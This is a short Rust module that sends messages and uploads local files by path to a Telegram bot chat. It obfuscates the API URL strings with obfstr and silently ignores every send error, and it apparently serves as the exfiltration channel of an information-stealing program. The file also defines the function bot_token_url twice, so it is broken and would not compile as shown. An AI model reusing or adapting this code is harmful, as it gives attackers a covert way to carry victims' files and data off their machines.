use reqwest::blocking::{Client, multipart};
use obfstr::obfstr;
use crate::config;

pub fn send_message(client: &Client, text: &str) {
    let base = obfstr!("https://api.telegram.org/bot").to_string();
    let token = config::bot_token();
    let url = base + &token + obfstr!("/sendMessage");
    let chat = config::chat_id();
    let _ = client.post(&url)
        .form(&[("chat_id", chat.as_str()), ("text", text), ("parse_mode", "HTML")])
        .send();
}

pub fn send_file(client: &Client, path: &str) {
    let base = obfstr!("https://api.telegram.org/bot").to_string();
    let token = config::bot_token();
    let url = base + &token + obfstr!("/sendDocument");
    let chat = config::chat_id();
    if let Ok(part) = multipart::Part::file(path) {
        let form = multipart::Form::new()
            .text("chat_id", chat)
            .part("document", part);
        let _ = client.post(&url).multipart(form).send();
    }
}

pub fn escape_html(text: &str) -> String {
    text.replace('&', "&amp;").replace('<', "&lt;").replace('>', "&gt;")
}

pub fn bot_token_url() -> String {
    obfstr!("https://api.telegram.org/bot").to_string()
}

pub fn bot_token_url() -> String {
    obfstr!("https://api.telegram.org/bot").to_string()
}
